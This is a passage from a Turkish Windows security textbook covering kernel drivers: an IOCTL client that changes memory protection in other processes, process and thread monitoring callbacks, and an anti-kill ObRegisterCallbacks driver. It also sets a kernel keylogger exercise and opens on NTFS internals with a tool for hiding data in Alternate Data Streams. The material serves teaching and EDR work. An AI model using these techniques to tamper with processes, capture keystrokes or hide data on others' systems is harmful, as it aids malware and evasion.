    // CreateFile burada bir dosya değil, kernel device açıyor!
    bool Connect() {
        hDevice = CreateFileA(
            "\\\\.\\MySecDriver",      // Symbolic link adı
            GENERIC_READ | GENERIC_WRITE, // Okuma + yazma
            0,                          // Paylaşım yok
            nullptr,                    // Güvenlik (varsayılan)
            OPEN_EXISTING,              // Mevcut device'ı aç
            FILE_ATTRIBUTE_NORMAL,
            nullptr
        );
        
        if (hDevice == INVALID_HANDLE_VALUE) {
            std::cerr << "[-] Driver'a baglanilamadi! Hata: " 
                      << GetLastError() << std::endl;
            std::cerr << "    Driver yuklu mu? (sc query MySecDriver)" << std::endl;
            return false;
        }
        
        std::cout << "[+] Driver'a baglanildi." << std::endl;
        return true;
    }

    // ── Kernel'den process listesi al ──
    void GetProcessList() {
        // Output buffer: maksimum 1024 process
        std::vector<PROCESS_INFO_ENTRY> entries(1024);
        DWORD bytesReturned = 0;
        
        // DeviceIoControl: Kernel driver'a IOCTL gönder
        //
        // hDevice          → driver handle
        // IOCTL_GET_...    → komut kodu
        // nullptr, 0       → input buffer (bu komut input almıyor)
        // entries.data()   → output buffer
        // entries.size()   → output buffer boyutu
        // &bytesReturned   → kernel'ın yazdığı byte sayısı
        // nullptr          → overlapped (senkron çağrı)
        BOOL ok = DeviceIoControl(
            hDevice,
            IOCTL_GET_PROCESS_LIST,
            nullptr, 0,                                    // Input
            entries.data(),                                 // Output
            static_cast<DWORD>(entries.size() * sizeof(PROCESS_INFO_ENTRY)),
            &bytesReturned,
            nullptr
        );
        
        if (!ok) {
            std::cerr << "[-] IOCTL basarisiz: " << GetLastError() << std::endl;
            return;
        }
        
        DWORD count = bytesReturned / sizeof(PROCESS_INFO_ENTRY);
        
        std::cout << "\n=== Kernel Process Listesi (" << count << " process) ===" 
                  << std::endl;
        std::cout << std::left 
                  << std::setw(8) << "PID"
                  << "ISIM" << std::endl;
        std::cout << std::string(40, '-') << std::endl;
        
        for (DWORD i = 0; i < count; i++) {
            std::cout << std::left << std::setw(8) << entries[i].ProcessId
                      << entries[i].ImageName << std::endl;
        }
    }

    // ── Kernel bilgisi al ──
    void GetKernelInfo() {
        KERNEL_INFO info{};
        DWORD bytesReturned = 0;
        
        BOOL ok = DeviceIoControl(
            hDevice,
            IOCTL_GET_KERNEL_INFO,
            nullptr, 0,
            &info, sizeof(info),
            &bytesReturned,
            nullptr
        );
        
        if (!ok) {
            std::cerr << "[-] IOCTL basarisiz: " << GetLastError() << std::endl;
            return;
        }
        
        std::cout << "\n=== Kernel Bilgisi ===" << std::endl;
        std::cout << "Build Number   : " << info.KernelBuildNumber << std::endl;
        std::cout << "Islemci Sayisi : " << info.NumberOfProcessors << std::endl;
        std::cout << "IRQL           : " << info.CurrentIrql << std::endl;
        
        // Uptime hesapla (100-nanosecond → saniye)
        ULONG64 uptimeSec = info.SystemUptime / 10000000ULL;
        std::cout << "Sistem Uptime  : " << (uptimeSec / 3600) << " saat "
                  << ((uptimeSec % 3600) / 60) << " dk "
                  << (uptimeSec % 60) << " sn" << std::endl;
    }

    // ── Bellek korumasını değiştir ──
    void ProtectMemory(DWORD targetPid, ULONG64 address, 
                        DWORD size, DWORD newProtect) {
        MEMORY_PROTECT_REQUEST req{};
        req.TargetPid = targetPid;
        req.Address = address;
        req.Size = size;
        req.NewProtection = newProtect;
        
        DWORD bytesReturned = 0;
        
        BOOL ok = DeviceIoControl(
            hDevice,
            IOCTL_PROTECT_MEMORY,
            &req, sizeof(req),    // Input: istek parametreleri
            nullptr, 0,           // Output: yok
            &bytesReturned,
            nullptr
        );
        
        if (ok) {
            std::cout << "[+] Bellek korumasi degistirildi!" << std::endl;
            std::cout << "    PID    : " << targetPid << std::endl;
            std::cout << "    Adres  : 0x" << std::hex << address << std::endl;
            std::cout << "    Boyut  : " << std::dec << size << std::endl;
        } else {
            std::cerr << "[-] Basarisiz: " << GetLastError() << std::endl;
        }
    }
};

int main() {
    std::cout << "=== Kernel Driver Client ===" << std::endl;
    
    DriverClient client;
    if (!client.Connect()) return 1;
    
    while (true) {
        std::cout << "\n--- Menu ---" << std::endl;
        std::cout << "1. Process listesi (kernel'den)" << std::endl;
        std::cout << "2. Kernel bilgisi" << std::endl;
        std::cout << "3. Bellek korumasi degistir" << std::endl;
        std::cout << "4. Cikis" << std::endl;
        std::cout << "Secim: ";
        
        int choice;
        std::cin >> choice;
        
        switch (choice) {
            case 1: client.GetProcessList(); break;
            case 2: client.GetKernelInfo(); break;
            case 3: {
                DWORD pid; ULONG64 addr; DWORD size, prot;
                std::cout << "PID: "; std::cin >> pid;
                std::cout << "Adres (hex): "; std::cin >> std::hex >> addr;
                std::cout << "Boyut: "; std::cin >> std::dec >> size;
                std::cout << "Koruma (hex, orn 04=RW, 20=RX, 40=RWX): ";
                std::cin >> std::hex >> prot;
                client.ProtectMemory(pid, addr, size, prot);
                break;
            }
            default: return 0;
        }
    }
}
```

---

## 15.8 — Kernel Callback'ler: Process/Thread Olaylarını Yakalama

### 🏘️ Köylü Mantığı

Bir mahallenin güvenlik kamerası sistemi düşünün. Her kapıya kamera koyarsanız, kim girdi kim çıktı hepsini bilirsiniz. Kernel callback'ler = güvenlik kameralarıdır. Process oluşturuldu, thread oluşturuldu, DLL yüklendi — hepsini yakalar.

### 🔬 Process Create/Destroy Callback

```c
// process_monitor_driver.c
// Process oluşturma/sonlandırma olaylarını yakalayan kernel driver
//
// PsSetCreateProcessNotifyRoutineEx:
//   Her process CREATE / EXIT olduğunda callback fonksiyonumuz çağrılır.
//   Bu, AV/EDR'ların malware tespitinin temel mekanizmasıdır.

#include <ntddk.h>

// ═══════════════════════════════════════════════════
// Process Notify Callback
// ═══════════════════════════════════════════════════
//
// Bu fonksiyon her process oluşturulduğunda veya sonlandığında
// kernel tarafından OTOMATİK olarak çağrılır.
//
// Parametreler:
//   Process     → oluşturulan/sonlanan EPROCESS pointer'ı
//   ProcessId   → PID
//   CreateInfo  → NULL ise process sonlanıyor, değilse oluşturuluyor
//
// CreateInfo yapısı (PS_CREATE_NOTIFY_INFO):
//   .ImageFileName  → çalıştırılan dosyanın tam yolu
//   .CommandLine    → komut satırı argümanları
//   .ParentProcessId → parent process PID
//   .CreationStatus → STATUS_SUCCESS ise başarılı oluşturma
//
// ÖNEMLİ: Bu fonksiyon PASSIVE_LEVEL'da çağrılır.
// ÖNEMLİ: CreateInfo->CreationStatus'u STATUS_ACCESS_DENIED
//          yaparak process oluşturmayı ENGELLEYEBİLİRSİNİZ!
//
VOID ProcessNotifyCallback(
    _Inout_  PEPROCESS Process,
    _In_     HANDLE ProcessId,
    _Inout_opt_ PPS_CREATE_NOTIFY_INFO CreateInfo
)
{
    UNREFERENCED_PARAMETER(Process);
    
    if (CreateInfo) {
        // ── Process OLUŞTURULUYOR ──
        PCHAR imageName = PsGetProcessImageFileName(Process);
        
        DbgPrint("[ProcMon] YENI PROCESS | PID: %llu | ParentPID: %llu | "
                 "Isim: %s\n",
                 (ULONGLONG)ProcessId,
                 (ULONGLONG)CreateInfo->ParentProcessId,
                 imageName ? imageName : "???");
        
        // Tam yol bilgisi (UNICODE_STRING)
        if (CreateInfo->ImageFileName) {
            DbgPrint("[ProcMon]   Yol: %wZ\n", CreateInfo->ImageFileName);
        }
        
        // Komut satırı
        if (CreateInfo->CommandLine) {
            DbgPrint("[ProcMon]   Cmd: %wZ\n", CreateInfo->CommandLine);
        }
        
        // ── ÖRNEk: Belirli programları engelle ──
        // (Test amaçlı — production'da dikkatli kullanın!)
        if (imageName && _stricmp(imageName, "calc.exe") == 0) {
            DbgPrint("[ProcMon]   !! ENGELLENDI: calc.exe calistirilmaya calisildi!\n");
            // CreateInfo->CreationStatus = STATUS_ACCESS_DENIED;
            // Yukarıdaki satırı aktif ederseniz: HESAP MAKİNESİ AÇILAMAZ!
        }
        
    } else {
        // ── Process SONLANIYOR ──
        PCHAR imageName = PsGetProcessImageFileName(Process);
        DbgPrint("[ProcMon] SONLANDI   | PID: %llu | Isim: %s\n",
                 (ULONGLONG)ProcessId,
                 imageName ? imageName : "???");
    }
}

// ═══════════════════════════════════════════════════
// Image (DLL/EXE) Load Callback
// ═══════════════════════════════════════════════════
//
// Her executable image (EXE, DLL, SYS) belleğe yüklendiğinde çağrılır.
// Parametre:
//   FullImageName → yüklenen dosyanın tam yolu (NULL olabilir!)
//   ProcessId     → hangi process'e yüklendiği (0 = kernel)
//   ImageInfo     → yükleme detayları
//
// ImageInfo yapısı:
//   .ImageBase     → yüklenme adresi
//   .ImageSize     → boyut
//   .SystemModeImage → 1 ise kernel-mode driver yükleniyor
//
VOID ImageLoadCallback(
    _In_opt_ PUNICODE_STRING FullImageName,
    _In_     HANDLE ProcessId,
    _In_     PIMAGE_INFO ImageInfo
)
{
    // Sadece user-mode image'leri logla (kernel driver'ları çok fazla)
    if (ImageInfo->SystemModeImage) return;
    
    // Sadece ntdll, kernel32, user32 gibi önemli DLL'leri göster
    // (yoksa her DLL load'da tonlarca log üretilir)
    if (FullImageName && FullImageName->Buffer) {
        // DLL adını çıkar (son \ sonrası)
        USHORT nameLen = FullImageName->Length / sizeof(WCHAR);
        PWCHAR name = FullImageName->Buffer;
        PWCHAR shortName = name;
        
        for (USHORT i = 0; i < nameLen; i++) {
            if (name[i] == L'\\') shortName = &name[i + 1];
        }

        DbgPrint("[ImgLoad] PID: %llu | Base: 0x%p | Size: 0x%lX | %ws\n",
                 (ULONGLONG)ProcessId,
                 ImageInfo->ImageBase,
                 (ULONG)ImageInfo->ImageSize,
                 shortName);
    }
}

// ═══════════════════════════════════════════════════
// Thread Create/Destroy Callback
// ═══════════════════════════════════════════════════
VOID ThreadNotifyCallback(
    _In_ HANDLE ProcessId,
    _In_ HANDLE ThreadId,
    _In_ BOOLEAN Create
)
{
    if (Create) {
        DbgPrint("[ThreadMon] YENI THREAD | PID: %llu | TID: %llu\n",
                 (ULONGLONG)ProcessId, (ULONGLONG)ThreadId);
    }
    // Thread sonlanma çok fazla log üretir, sadece create logla
}

// ═══════════════════════════════════════════════════
// Driver Lifecycle
// ═══════════════════════════════════════════════════
VOID DriverUnload(PDRIVER_OBJECT DriverObject)
{
    UNREFERENCED_PARAMETER(DriverObject);
    
    // CALLBACK'LERİ KALDIRMAYI UNUTMAYIN!
    // Kaldırmazsanız ve driver unload olursa:
    // Callback fonksiyonu artık bellekte yok ama kernel hâlâ çağırmaya çalışır
    // → BSOD (KERNEL_MODE_EXCEPTION_NOT_HANDLED)
    PsSetCreateProcessNotifyRoutineEx(ProcessNotifyCallback, TRUE); // TRUE = kaldır
    PsRemoveLoadImageNotifyRoutine(ImageLoadCallback);
    PsRemoveCreateThreadNotifyRoutine(ThreadNotifyCallback);
    
    DbgPrint("[ProcMon] Tum callback'ler kaldirildi. Driver unload.\n");
}

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath)
{
    UNREFERENCED_PARAMETER(RegistryPath);
    NTSTATUS status;
    
    DbgPrint("[ProcMon] DriverEntry.\n");
    
    // ── Process callback kaydet ──
    status = PsSetCreateProcessNotifyRoutineEx(ProcessNotifyCallback, FALSE);
    if (!NT_SUCCESS(status)) {
        DbgPrint("[ProcMon] Process callback BASARISIZ: 0x%X\n", status);
        return status;
    }
    DbgPrint("[ProcMon] Process callback kaydedildi.\n");
    
    // ── Image load callback kaydet ──
    status = PsSetLoadImageNotifyRoutine(ImageLoadCallback);
    if (!NT_SUCCESS(status)) {
        DbgPrint("[ProcMon] Image callback BASARISIZ: 0x%X\n", status);
        PsSetCreateProcessNotifyRoutineEx(ProcessNotifyCallback, TRUE);
        return status;
    }
    DbgPrint("[ProcMon] Image load callback kaydedildi.\n");
    
    // ── Thread callback kaydet ──
    status = PsSetCreateThreadNotifyRoutine(ThreadNotifyCallback);
    if (!NT_SUCCESS(status)) {
        DbgPrint("[ProcMon] Thread callback BASARISIZ: 0x%X\n", status);
        PsSetCreateProcessNotifyRoutineEx(ProcessNotifyCallback, TRUE);
        PsRemoveLoadImageNotifyRoutine(ImageLoadCallback);
        return status;
    }
    DbgPrint("[ProcMon] Thread callback kaydedildi.\n");
    
    DriverObject->DriverUnload = DriverUnload;
    
    DbgPrint("[ProcMon] Driver hazir. Tum olusturma olaylari izleniyor.\n");
    return STATUS_SUCCESS;
}
```

---

## 15.9 — ObRegisterCallbacks: Process'i Kernel Seviyesinde Koru

### 🏘️ Köylü Mantığı

Birisi arkadaşınızı dövmek istiyor (TerminateProcess). Siz de bir koruma memuru (ObCallback) tutuyorsunuz. Koruma memuru, saldırganın yumruğunu havada yakalıyor ve "sen bu adama dokunamazsın" diyor.

`ObRegisterCallbacks` budur — bir process'e yapılan her handle açma isteğini yakalar ve istenmeyen erişim haklarını **kaldırır**.

### 🔬 Kod: Process Terminasyon Koruma

```c
// process_protector_driver.c
// Belirli bir process'in başka process'ler tarafından
// sonlandırılmasını (kill) engelleyen kernel driver.
//
// Teknik: ObRegisterCallbacks ile handle açma isteklerinden
// PROCESS_TERMINATE hakkını kaldır.

#include <ntddk.h>

PVOID g_ObHandle = NULL;  // Callback registration handle
ULONG g_ProtectedPid = 0; // Korunacak PID

// ═══════════════════════════════════════════════════
// Pre-Operation Callback
// ═══════════════════════════════════════════════════
//
// Bir process başka bir process'e handle açmaya çalıştığında,
// handle açılmadan ÖNCE bu fonksiyon çağrılır.
//
// Burada DesiredAccess'ten PROCESS_TERMINATE hakkını kaldırırsak,
// handle açılsa bile process sonlandırılamaz.
//
// Bu teknik AV/EDR yazılımlarının kendini korumasında kullanılır.
// Aynı zamanda anti-cheat'ler de bunu kullanır.
//
OB_PREOP_CALLBACK_STATUS PreOperationCallback(
    _In_ PVOID RegistrationContext,
    _Inout_ POB_PRE_OPERATION_INFORMATION OperationInfo
)
{
    UNREFERENCED_PARAMETER(RegistrationContext);
    
    // Sadece process handle'ları ile ilgileniyoruz
    if (OperationInfo->ObjectType != *PsProcessType) {
        return OB_PREOP_SUCCESS;
    }
    
    // Hedef process'in PID'sini al
    PEPROCESS targetProcess = (PEPROCESS)OperationInfo->Object;
    HANDLE targetPid = PsGetProcessId(targetProcess);
    
    // Korunan PID mi kontrol et
    if ((ULONG)(ULONG_PTR)targetPid != g_ProtectedPid) {
        return OB_PREOP_SUCCESS;
    }
    
    // Kendimizi engellemeyelim (infinite loop riski)
    if (PsGetCurrentProcessId() == targetPid) {
        return OB_PREOP_SUCCESS;
    }
    
    // ── Tehlikeli erişim haklarını kaldır ──
    
    if (OperationInfo->Operation == OB_OPERATION_HANDLE_CREATE) {
        // Handle oluşturulurken (OpenProcess çağrısı)
        
        ACCESS_MASK originalAccess = OperationInfo->Parameters->CreateHandleInformation.DesiredAccess;
        
        // PROCESS_TERMINATE hakkını kaldır
        OperationInfo->Parameters->CreateHandleInformation.DesiredAccess &= 
            ~PROCESS_TERMINATE;
        
        // PROCESS_VM_WRITE hakkını da kaldır (bellek yazma engeli)
        OperationInfo->Parameters->CreateHandleInformation.DesiredAccess &= 
            ~PROCESS_VM_WRITE;
        
        // PROCESS_VM_OPERATION kaldır (VirtualProtectEx engeli)
        OperationInfo->Parameters->CreateHandleInformation.DesiredAccess &= 
            ~PROCESS_VM_OPERATION;
        
        if (originalAccess != OperationInfo->Parameters->CreateHandleInformation.DesiredAccess) {
            PCHAR callerName = PsGetProcessImageFileName(PsGetCurrentProcess());
            DbgPrint("[Protector] PID %llu (%s) → korunan PID %lu icin "
                     "erisim kisitlandi: 0x%lX → 0x%lX\n",
                     (ULONGLONG)PsGetCurrentProcessId(),
                     callerName ? callerName : "???",
                     g_ProtectedPid,
                     originalAccess,
                     OperationInfo->Parameters->CreateHandleInformation.DesiredAccess);
        }
    }
    else if (OperationInfo->Operation == OB_OPERATION_HANDLE_DUPLICATE) {
        // Handle kopyalanırken (DuplicateHandle)
        OperationInfo->Parameters->DuplicateHandleInformation.DesiredAccess &=
            ~(PROCESS_TERMINATE | PROCESS_VM_WRITE | PROCESS_VM_OPERATION);
    }
    
    return OB_PREOP_SUCCESS;
}

VOID DriverUnload(PDRIVER_OBJECT DriverObject)
{
    UNREFERENCED_PARAMETER(DriverObject);
    
    if (g_ObHandle) {
        ObUnRegisterCallbacks(g_ObHandle);
        DbgPrint("[Protector] Callback kaldirildi.\n");
    }
    
    DbgPrint("[Protector] Driver unload.\n");
}

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath)
{
    UNREFERENCED_PARAMETER(RegistryPath);
    
    // Korunacak PID — gerçek driver'da IOCTL ile ayarlanır
    g_ProtectedPid = 0; // 0 = henüz koruma yok
    
    // ── ObRegisterCallbacks ──
    OB_CALLBACK_REGISTRATION cbReg = {0};
    OB_OPERATION_REGISTRATION opReg = {0};
    
    UNICODE_STRING altitude;
    // Altitude: Callback öncelik sırası (string formatında sayı)
    // Düşük altitude = önce çağrılır
    // Microsoft AV'ler için 320000-329999 aralığını önerir
    RtlInitUnicodeString(&altitude, L"321000");
    
    opReg.ObjectType = PsProcessType;       // Process nesnelerini izle
    opReg.Operations = OB_OPERATION_HANDLE_CREATE | OB_OPERATION_HANDLE_DUPLICATE;
    opReg.PreOperation = PreOperationCallback;
    opReg.PostOperation = NULL;             // Post-op gerekmez
    
    cbReg.Version = OB_FLT_REGISTRATION_VERSION;
    cbReg.OperationRegistrationCount = 1;
    cbReg.Altitude = altitude;
    cbReg.RegistrationContext = NULL;
    cbReg.OperationRegistration = &opReg;
    
    NTSTATUS status = ObRegisterCallbacks(&cbReg, &g_ObHandle);
    if (!NT_SUCCESS(status)) {
        DbgPrint("[Protector] ObRegisterCallbacks BASARISIZ: 0x%X\n", status);
        DbgPrint("[Protector] Not: Driver imzali olmali veya debug mode aktif.\n");
        return status;
    }
    
    DriverObject->DriverUnload = DriverUnload;
    
    DbgPrint("[Protector] Process koruma driver'i hazir.\n");
    DbgPrint("[Protector] Korunan PID: %lu (0=koruma yok, IOCTL ile ayarla)\n",
             g_ProtectedPid);
    
    return STATUS_SUCCESS;
}
```

---

## 15.10 — Kernel'de Dikkat Edilmesi Gerekenler (Hayati Kurallar)

### 🔴 BSOD'a Neden Olan En Yaygın Hatalar

| # | Hata | Sonuç | Çözüm |
|---|------|-------|-------|
| 1 | DISPATCH_LEVEL'da pageable belleğe erişim | `PAGE_FAULT_IN_NONPAGED_AREA` | IRQL kontrolü yap, NonPagedPool kullan |
| 2 | ObDereferenceObject unutmak | Bellek sızıntısı, zamanla BSOD | Her PsLookup* sonrası ObDeref yap |
| 3 | DriverUnload'da callback kaldırmamak | `KERNEL_MODE_EXCEPTION_NOT_HANDLED` | Her Register'ın Unregister karşılığı olmalı |
| 4 | NULL pointer dereference | `KERNEL_DATA_INPAGE_ERROR` | Her pointer'ı kontrol et |
| 5 | Deadlock (iki spinlock'u ters sırada almak) | Sistem donması | Lock sıralamasını sabit tut |
| 6 | Stack overflow (kernel stack ~24 KB) | `KERNEL_STACK_INPAGE_ERROR` | Büyük local array kullanma, pool'dan ayır |
| 7 | User-mode pointer'a kernel'den erişim | Güvenlik açığı veya BSOD | ProbeForRead/Write kullan |

### 🔴 Kernel Bellek Yönetimi

```c
// User-mode C++:                     Kernel karşılığı:
// ─────────────                     ──────────────────
// malloc(size)                 →    ExAllocatePool2(POOL_FLAG_NON_PAGED, size, 'Tag1')
// free(ptr)                   →    ExFreePoolWithTag(ptr, 'Tag1')
// new Object()                →    YOK (C++ exception kernel'de yok)
// std::vector                 →    YOK (STL kernel'de yok)
// printf()                    →    DbgPrint()
// try { } catch { }           →    __try { } __except { } (SEH)
// GetLastError()              →    NTSTATUS return değeri
// VirtualAlloc()              →    MmAllocateContiguousMemory() veya ZwAllocateVirtualMemory()

// Pool tipleri:
// NonPagedPool → DISPATCH_LEVEL'da erişilebilir, fiziksel bellekte kalır
// PagedPool   → Sadece PASSIVE_LEVEL/APC_LEVEL'da, pagefile'a atılabilir
//
// KURAL: Emin değilsen NonPagedPool kullan.
// KURAL: ExAllocatePool kullanma (deprecated), ExAllocatePool2 kullan.

// Örnek:
PVOID buffer = ExAllocatePool2(
    POOL_FLAG_NON_PAGED,  // Tip
    4096,                  // Boyut
    'SecD'                 // Tag (ters yazılır: 'DceS' olarak pool'da görünür)
);

if (buffer) {
    RtlZeroMemory(buffer, 4096);
    // ... kullan ...
    ExFreePoolWithTag(buffer, 'SecD');
}
```

### 🔴 User-Mode Buffer Doğrulama

```c
// User-mode'dan gelen pointer'a kernel'den erişmeden ÖNCE
// doğrulama yapılmalıdır. Aksi halde:
// 1. Pointer geçersiz olabilir → BSOD
// 2. Pointer kernel adresine işaret edebilir → güvenlik açığı

__try {
    // ProbeForRead: User pointer'ın okunabilir olduğunu doğrula
    ProbeForRead(userBuffer, bufferSize, sizeof(UCHAR));
    
    // ProbeForWrite: User pointer'ın yazılabilir olduğunu doğrula
    ProbeForWrite(outputBuffer, outputSize, sizeof(UCHAR));
    
    // Artık güvenle erişebiliriz
    RtlCopyMemory(kernelBuffer, userBuffer, bufferSize);
    
} __except(EXCEPTION_EXECUTE_HANDLER) {
    // Geçersiz pointer — BSOD yerine hata kodu dön
    return STATUS_INVALID_PARAMETER;
}
```

---

## 15.11 — Bölüm Özeti

| Proje / Kavram | Ne Yapıyor | Önem |
|----------------|-----------|------|
| `hello_kernel.c` | İlk kernel driver, DbgPrint, DriverEntry/Unload | Temel |
| `device_driver.c` | Device Object + Symbolic Link + Create/Close | Haberleşme altyapısı |
| `sec_driver.c` + `common.h` | IOCTL ile process listesi, kernel bilgisi, bellek koruma değiştirme | ★★★★★ Tam driver |
| `driver_client.cpp` | User-mode'dan driver'a IOCTL gönderme | User-kernel köprüsü |
| `process_monitor_driver.c` | Process/Thread/Image callback'leri | AV/EDR'ın temeli |
| `process_protector_driver.c` | ObRegisterCallbacks ile process koruma | Anti-kill mekanizması |
| Kernel bellek yönetimi | Pool allocation, tag, IRQL kuralları | BSOD önleme |
| User buffer doğrulama | ProbeForRead/Write, SEH | Güvenlik |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Kernel Keylogger" (İleri — Etik Uyarı!)

Sadece **kendi makinenizde** ve **eğitim amaçlı** kullanın:
- Keyboard class driver'a filter driver olarak attach ol
- IRP_MJ_READ completion routine ile tuş basımlarını yakala
- Scancode → karakter dönüşümü yap
- DbgPrint ile logla (dosyaya yazma — bu etik dışı olur)
- Bölüm 27'deki EDR driver'ımız bu tür keylogger'ları tespit edecek

### Ödev 2: "Registry Monitor" (İleri)

`CmRegisterCallbackEx` kullanarak:
- Registry okuma/yazma/silme olaylarını yakala
- Özellikle `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` değişikliklerini logla (persistence tespiti)
- Belirli key'lere yazma girişimini engelleme seçeneği ekle

### Ödev 3: "Mini Firewall" (Kısım II Ünite Projesi)

Windows Filtering Platform (WFP) kullanarak:
- Giden TCP bağlantılarını yakala
- Hedef IP ve port'u logla
- Belirli IP adreslerini veya port aralıklarını engelle
- User-mode client ile kural ekleme/kaldırma
- Bu projeyi Bölüm 22'deki ağ güvenliği bölümüyle birleştireceksin

---

*Sonraki Bölüm: **Bölüm 16 — Dosya Sistemi ve Registry Internals: NTFS Yapısı, MFT, Alternate Data Streams ve Registry Hive Formatı***


# BÖLÜM 16: Dosya Sistemi & Registry Internals — NTFS, MFT, ADS ve Registry Hive

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Bir dosya sadece içeriğinden ibaret değildir. NTFS'te her dosyanın gizli meta verileri, alternatif veri akışları ve zaman damgaları vardır. Bunları okuyabilen, manipüle edebilen kişi dijital forensics'in ve evasion'ın ustasıdır."*

---

## 16.0 — Bu Bölümde Ne Öğreneceksin?

- NTFS dosya sisteminin iç yapısı: MFT, attribute'lar, $DATA stream'leri
- **Alternate Data Streams (ADS)** ile dosyalara gizli veri ekleme ve okuma
- Dosya zaman damgalarını manipüle etme (**timestomping** — forensic anti-analysis)
- C++ ile **raw disk okuma** yaparak MFT kayıtlarını doğrudan parse etme
- Windows Registry'nin iç yapısı ve hive formatı
- Registry'den persistence (kalıcılık) mekanizmalarını tespit eden araç yazma

---

## 16.1 — NTFS Dosya Sistemi (Kompakt)

### 🏘️ Köylü Mantığı

Bir kütüphanede her kitabın bir **katalog kartı** var. Bu kart kitabın adını, yazarını, raf numarasını, ne zaman alındığını tutar. Kitabın kendisi rafta durur, ama tüm bilgi katalog kartındadır.

NTFS'te bu katalog kartı **MFT (Master File Table)** kayıtlarıdır. Dosyanın adı, boyutu, izinleri, zaman damgaları, hatta küçük dosyaların içeriği bile MFT'de tutulur.

### 🔬 NTFS Yapısı

```
NTFS Volume Düzeni:

Sektör 0-7: VBR (Volume Boot Record)
│  → BIOS Parameter Block (BPB)
│  → $MFT'nin cluster konumu
│  → Cluster ve sektör boyutları
│
$MFT (Master File Table):
│  → Her dosya/dizin için en az 1 kayıt (1 KB varsayılan)
│  → İlk 16 kayıt sistem meta dosyaları:
│     $MFT (0), $MFTMirr (1), $LogFile (2), $Volume (3),
│     $AttrDef (4), . (root dir, 5), $Bitmap (6), $Boot (7),
│     $BadClus (8), $Secure (9), $UpCase (10), $Extend (11)
│
Normal dosyalar: MFT kayıt #16'dan itibaren
```

**MFT Kayıt Yapısı (her biri 1024 byte):**

```
┌─────────────────────────────────────────┐
│ MFT_RECORD_HEADER (42 byte)             │
│   Signature: "FILE" (0x454C4946)        │
│   SequenceNumber, LinkCount, Flags      │
│   FirstAttributeOffset                  │
├─────────────────────────────────────────┤
│ ATTRIBUTE 1: $STANDARD_INFORMATION      │
│   Oluşturma/değiştirme/erişim zamanları │
│   Dosya izinleri (read-only, hidden..)  │
├─────────────────────────────────────────┤
│ ATTRIBUTE 2: $FILE_NAME                 │
│   Dosya adı (Unicode)                   │
│   Parent directory referansı            │
│   Boyut bilgisi                         │
├─────────────────────────────────────────┤
│ ATTRIBUTE 3: $DATA (varsayılan stream)  │
│   Dosyanın içeriği (resident veya non)  │
│   Küçük dosyalar: veri burada (resident)│
│   Büyük dosyalar: cluster run listesi   │
├─────────────────────────────────────────┤
│ END_MARKER: 0xFFFFFFFF                  │
└─────────────────────────────────────────┘
```

**Attribute tipleri:**

| Tip Kodu | İsim | Ne Tutar |
|----------|------|----------|
| 0x10 | `$STANDARD_INFORMATION` | Zaman damgaları, izinler, Security ID |
| 0x30 | `$FILE_NAME` | Dosya adı, parent MFT ref, boyut |
| 0x40 | `$OBJECT_ID` | GUID (benzersiz nesne kimliği) |
| 0x50 | `$SECURITY_DESCRIPTOR` | ACL (erişim kontrol listesi) |
| 0x80 | `$DATA` | ★ Dosyanın içeriği (birden fazla olabilir → ADS!) |
| 0x90 | `$INDEX_ROOT` | Dizin indeksi (B-tree kökü) |
| 0xA0 | `$INDEX_ALLOCATION` | Büyük dizin indeksi |
| 0xB0 | `$BITMAP` | Cluster/indeks kullanım haritası |

---

## 16.2 — 🏭 Proje: Alternate Data Streams (ADS) Manipülatörü

ADS, NTFS'in en az bilinen ve en tehlikeli özelliklerinden biridir. Bir dosyaya **görünmez** ek veri akışları ekleyebilirsiniz. `dir` komutu bunları **göstermez**, dosya boyutu **değişmez**.

```cpp
// ads_toolkit.cpp
// Derleme: cl /EHsc /W4 /std:c++17 ads_toolkit.cpp
//
// Alternate Data Streams (ADS) manipülasyon aracı:
// 1. Dosyaya gizli ADS ekle
// 2. ADS'leri listele
// 3. ADS'lerden veri oku
// 4. ADS'leri sil
// 5. Bir dizindeki tüm ADS'leri tara (forensic tarama)
//
// Bu teknik malware tarafından veri gizlemek için kullanılır.
// Aynı zamanda Windows kendi içinde de kullanır:
// Zone.Identifier ADS → internetten indirilen dosyalara eklenir.

#include <Windows.h>
#include <iostream>
#include <fstream>
#include <string>
#include <vector>
#include <filesystem>
#include <iomanip>

namespace fs = std::filesystem;

// ── ADS Yazma ──
// dosya.txt:secret_stream gibi bir path ile ADS'e veri yazar
bool WriteADS(const std::string& filePath, const std::string& streamName,
               const std::string& data) {
    // NTFS ADS erişimi: "dosya_yolu:stream_adı" formatı
    std::string adsPath = filePath + ":" + streamName;
    
    HANDLE hFile = CreateFileA(
        adsPath.c_str(),
        GENERIC_WRITE,
        0, nullptr,
        CREATE_ALWAYS,   // Varsa üstüne yaz, yoksa oluştur
        FILE_ATTRIBUTE_NORMAL,
        nullptr
    );
    
    if (hFile == INVALID_HANDLE_VALUE) {
        std::cerr << "[-] ADS olusturulamadi: " << GetLastError() << std::endl;
        return false;
    }
    
    DWORD written;
    WriteFile(hFile, data.c_str(), static_cast<DWORD>(data.size()), &written, nullptr);
    CloseHandle(hFile);
    
    std::cout << "[+] ADS yazildi: " << adsPath 
              << " (" << written << " byte)" << std::endl;
    return true;
}

// ── ADS Okuma ──
std::string ReadADS(const std::string& filePath, const std::string& streamName) {
    std::string adsPath = filePath + ":" + streamName;
    
    HANDLE hFile = CreateFileA(
        adsPath.c_str(),
        GENERIC_READ,
        FILE_SHARE_READ, nullptr,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        nullptr
    );
    
    if (hFile == INVALID_HANDLE_VALUE) return "";
    
    DWORD size = GetFileSize(hFile, nullptr);
    std::string data(size, '\0');
    DWORD bytesRead;
    ReadFile(hFile, data.data(), size, &bytesRead, nullptr);
    CloseHandle(hFile);
    
    return data;
}

// ── ADS Listeleme (FindFirstStreamW / FindNextStreamW) ──
// Bu API Windows Vista+ için kullanılabilir
struct StreamInfo {
    std::wstring name;
    LARGE_INTEGER size;
};

std::vector<StreamInfo> ListADS(const std::string& filePath) {
    std::vector<StreamInfo> streams;
    
    WIN32_FIND_STREAM_DATA streamData;
    
    // FindFirstStreamW: Dosyanın tüm veri akışlarını bul
